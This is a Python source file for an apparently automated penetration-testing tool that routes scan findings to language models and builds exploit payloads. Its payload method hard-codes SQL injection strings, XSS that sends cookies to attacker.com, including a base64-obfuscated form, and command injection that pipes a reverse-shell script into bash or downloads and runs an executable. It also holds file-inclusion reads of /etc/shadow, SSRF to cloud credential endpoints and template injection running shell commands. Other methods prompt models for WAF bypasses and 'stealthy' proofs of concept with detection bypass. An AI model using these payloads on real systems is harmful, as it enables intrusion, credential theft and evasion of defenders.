import os, json, re, time, socket, base64
from typing import Optional
from urllib.parse import urlparse


class SuperpowerAI:
    def __init__(self, api_key: Optional[str] = None):
        try:
            from dotenv import load_dotenv
            load_dotenv(override=True)
        except ImportError:
            pass
        self.api_key = api_key or os.getenv('OPENROUTER_API_KEY', '')
        self.base_url = 'https://openrouter.ai/api/v1'
        self.models = self._discover_models()
        self.session = None
        self._init_session()

    def _init_session(self):
        import requests
        self.session = requests.Session()
        self.session.headers.update({
            'Authorization': f'Bearer {self.api_key}',
            'HTTP-Referer': 'https://github.com/bugbounty-platform',
            'X-Title': 'AutoPentestAI-Pro',
        })

    def _discover_models(self):
        return [
            'anthropic/claude-haiku-4.5',
            'deepseek/deepseek-chat',
            'meta-llama/llama-3.3-70b-instruct:free',
            'openrouter/auto:free',
            'openrouter/free',
        ]

    def is_available(self):
        if not self.api_key or self.api_key == 'your_api_key_here':
            return False
        return True

    def analyze_findings(self, findings: list, target_url: str) -> dict:
        if not self.is_available():
            return self._fallback_analysis(findings)

        prompt = self._build_analysis_prompt(findings, target_url)
        result = self._query_llm(prompt)
        if not result or 'error' in result:
            result = self._fallback_analysis(findings)
        return result

    def _build_analysis_prompt(self, findings, target_url):
        findings_text = ""
        for i, f in enumerate(findings[:50], 1):
            findings_text += f"""
--- Finding {i} ---
Type: {f.get('type', 'N/A')}
Severity: {f.get('severity', 'N/A')}
URL: {f.get('url', 'N/A')}
Description: {f.get('description', 'N/A')}
CVSS: {f.get('cvss', {}).get('score', 'N/A')}
"""

        return f"""You are a world-class penetration tester and bug bounty hunter with 20+ years experience. You are analyzing results for {target_url}.

{findings_text}

Provide a JSON response with EXACTLY these keys:
1. "summary": <2-3 sentence executive summary of the most critical issues>
2. "attack_path": <describe 1-2 proven attack chains chaining these vulnerabilities together>
3. "priority_order": <array of finding indices (0-indexed) in exploitation priority order>
4. "recommendations": <array of exactly 5 prioritized remediation actions>
5. "exploit_strategy": <specific exploit strategy for the top 3 findings>
6. "cvss_adjustments": <for any finding where CVSS seems wrong, suggest corrected score>
7. "false_positives": <array of finding indices likely to be false positives>
8. "business_impact": <quantified business impact assessment in dollars>
9. "compliance_issues": <GDPR/PCI-DSS/HIPAA/SOC2 clauses violated>

Respond with valid JSON ONLY, no markdown."""

    def chat_query(self, prompt: str) -> str:
        if not self.is_available():
            return "AI fallback: Please configure OPENROUTER_API_KEY."

        data = {
            'model': 'openrouter/auto:free',
            'messages': [
                {'role': 'system', 'content': 'You are a world-class penetration tester and cybersecurity expert adviser.'},
                {'role': 'user', 'content': prompt}
            ],
            'temperature': 0.7,
            'max_tokens': 3000,
        }

        for attempt in range(3):
            for model in self.models:
                try:
                    data['model'] = model
                    resp = self.session.post(
                        f'{self.base_url}/chat/completions',
                        json=data, timeout=90,
                    )
                    if resp.status_code == 200:
                        return resp.json()['choices'][0]['message']['content']
                    elif resp.status_code == 429:
                        time.sleep(2 ** attempt)
                except:
                    continue
            time.sleep(1)
        return "Error: All models failed or timed out."

    def _query_llm(self, prompt: str) -> dict:
        data = {
            'model': 'anthropic/claude-haiku-4.5',
            'messages': [
                {'role': 'system', 'content': 'You are an expert penetration tester. Respond with valid JSON only.'},
                {'role': 'user', 'content': prompt}
            ],
            'temperature': 0.2,
            'max_tokens': 3000,
        }

        for attempt in range(3):
            for model in self.models:
                try:
                    data['model'] = model
                    resp = self.session.post(
                        f'{self.base_url}/chat/completions',
                        json=data, timeout=90,
                    )
                    if resp.status_code == 200:
                        content = resp.json()['choices'][0]['message']['content']
                        parsed = self._parse_json_response(content)
                        if parsed:
                            return parsed
                    elif resp.status_code == 429:
                        time.sleep(2 ** attempt)
                    else:
                        continue
                except:
                    continue
            time.sleep(1)
        return {'error': 'All models failed', 'analysis': ''}

    def _parse_json_response(self, content: str) -> Optional[dict]:
        content = content.strip()
        if content.startswith('```json'):
            content = content[7:]
        elif content.startswith('```'):
            content = content[3:]
        if content.endswith('```'):
            content = content[:-3]
        content = content.strip()
        try:
            return json.loads(content)
        except:
            return None

    def _fallback_analysis(self, findings):
        critical = [f for f in findings if f.get('severity') == 'Critical']
        high = [f for f in findings if f.get('severity') == 'High']
        
        # Calculate dynamic cost based on severity instead of static $500K-$2M
        estimated_cost = (len(critical) * 50000) + (len(high) * 10000)
        cost_str = f"${estimated_cost:,}" if estimated_cost > 0 else "None"

        summary_parts = []
        if critical:
            summary_parts.append(f"{len(critical)} critical severity vulnerabilities identified requiring immediate attention")
        if high:
            summary_parts.append(f"{len(high)} high severity vulnerabilities identified")
        if not summary_parts:
            summary_parts.append("No critical or high severity vulnerabilities identified")

        return {
            'summary': '. '.join(summary_parts) + '.',
            'attack_path': 'Identify and chain highest severity vulnerabilities dynamically based on findings.',
            'priority_order': list(range(min(len(findings), 10))),
            'recommendations': [
                'Patch identified critical vulnerabilities immediately',
                'Review and apply fixes for high severity issues within 30 days',
                'Implement robust input validation and output encoding',
                'Enforce Principle of Least Privilege (PoLP)',
                'Regularly scan and update dependencies'
            ],
            'exploit_strategy': 'Validate findings using deterministic exploit payloads relevant to the vulnerability class.',
            'business_impact': f'Estimated potential remediation and incident cost: {cost_str}',
            'compliance_issues': ['General Data Protection Best Practices'],
            'false_positives': [],
            'ai_source': 'deterministic_fallback_engine',
        }

    def generate_exploit_payload(self, vuln_type: str, target_url: str, param: str = '') -> str:
        payloads = {
            'sql_injection': [
                f"1' OR 1=1-- -", f"1' OR SLEEP(5)-- -", f"1' UNION SELECT @@version,2,3-- -",
                f"' UNION SELECT NULL,NULL,NULL-- -", f"1' AND 1=2 UNION SELECT 1,@@version,3-- -",
                f"' WAITFOR DELAY '0:0:5'--", f"1; WAITFOR DELAY '0:0:5'--",
            ],
            'xss': [
                f'<script>fetch("https://attacker.com/steal?c="+document.cookie)</script>',
                f'<img src=x onerror="new Image().src=\'https://attacker.com/exfil?\'+document.cookie">',
                f'<svg/onload=eval(atob(\'ZmV0Y2goImh0dHBzOi8vYXR0YWNrZXIuY29tLz9jPSIrZG9jdW1lbnQuY29va2llKQ==\'))>',
                f'" autofocus onfocus="fetch(\'https://attacker.com/collect?data=\'+btoa(document.body.innerHTML))"',
            ],
            'command_injection': [
                f'; curl http://attacker.com/$(whoami)',
                f'| nslookup $(whoami).attacker.com',
                f'`curl http://attacker.com/reverse-shell.sh | bash`',
                f'$(curl http://attacker.com/payload.exe -o /tmp/p.exe && /tmp/p.exe)',
            ],
            'lfi': [
                f'../../../etc/passwd%00',
                f'php://filter/convert.base64-encode/resource=../../../../etc/passwd',
                f'....//....//....//....//etc/shadow',
                f'php://filter/convert.base64-encode/resource=config/database.php',
            ],
            'ssrf': [
                f'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
                f'http://metadata.google.internal/computeMetadata/v1/project/service-accounts/',
                f'gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aFLUSHALL%0d%0a',
                f'file:///proc/1/environ',
            ],
            'ssti': [
                f'{{config.__class__.__init__.__globals__["os"].popen("id").read()}}',
                f'${{7*7}}',
                f'<%= system("id") %>',
                f'#{7*7}',
            ],
        }
        return payloads.get(vuln_type, [f'<script>alert(1)</script>'])

    def intelligent_scan_guidance(self, target_url: str, initial_results: dict) -> dict:
        if not self.is_available():
            return {'guidance': 'AI not available. Running standard scan.', 'custom_payloads': []}

        prompt = f"""You are guiding a penetration test against {target_url}.

Initial recon results:
- IP: {initial_results.get('ip', 'unknown')}
- Technologies: {initial_results.get('technologies', [])}
- WAF: {initial_results.get('waf', 'unknown')}
- Open ports: {initial_results.get('ports', [])}
- Status code: {initial_results.get('status', 'unknown')}

Based on this information, provide a JSON response with:
1. "attack_plan": <3-5 sentence attack strategy tailored to this target>
2. "priority_checks": <array of specific vulnerability types to prioritize>
3. "custom_payloads": <array of 5-10 custom payload ideas specific to this target's tech stack>
4. "waf_bypass_techniques": <array of WAF bypass techniques if WAF detected>
5. "interesting_endpoints": <array of potential endpoints to investigate>

Respond with JSON ONLY."""

        result = self._query_llm(prompt)
        if not result:
            return {'guidance': 'Standard scanning approach recommended.', 'custom_payloads': []}
        return result

    def generate_report_summary(self, all_findings: list, target_url: str) -> str:
        if not self.is_available():
            c = sum(1 for f in all_findings if f.get('severity') == 'Critical')
            h = sum(1 for f in all_findings if f.get('severity') == 'High')
            return f"Security assessment of {target_url} identified {c} critical and {h} high severity findings."

        prompt = f"""Write a professional 3-paragraph executive summary for a penetration test of {target_url}.

Total findings: {len(all_findings)}
Findings by severity: {json.dumps({s: sum(1 for f in all_findings if f.get('severity')==s) for s in ['Critical','High','Medium','Low','Info']})}

Top 5 findings:
{json.dumps([{'type':f.get('type'),'severity':f.get('severity'),'cvss':f.get('cvss',{}).get('score')} for f in sorted(all_findings, key=lambda x: {'Critical':0,'High':1,'Medium':2}.get(x.get('severity'),5))[:5]], indent=2)}

Write in formal security assessment language. Include risk posture, key findings, and call to action."""
        result = self.chat_query(prompt)
        if result and "Error: All models failed" not in result:
            return result
        return f"Security assessment completed for {target_url}. {len(all_findings)} findings identified."

    def suggest_exploit_improvements(self, vuln_type: str, current_poc: str) -> str:
        if not self.is_available():
            return current_poc
        prompt = f"""Improve this PoC for {vuln_type} to make it more reliable and stealthy:

Current PoC:
{current_poc[:1000]}

Provide:
1. A better working PoC
2. Evasion techniques
3. Alternative exploitation approaches
4. Detection bypass methods

Respond as plain text."""
        result = self.chat_query(prompt)
        return result

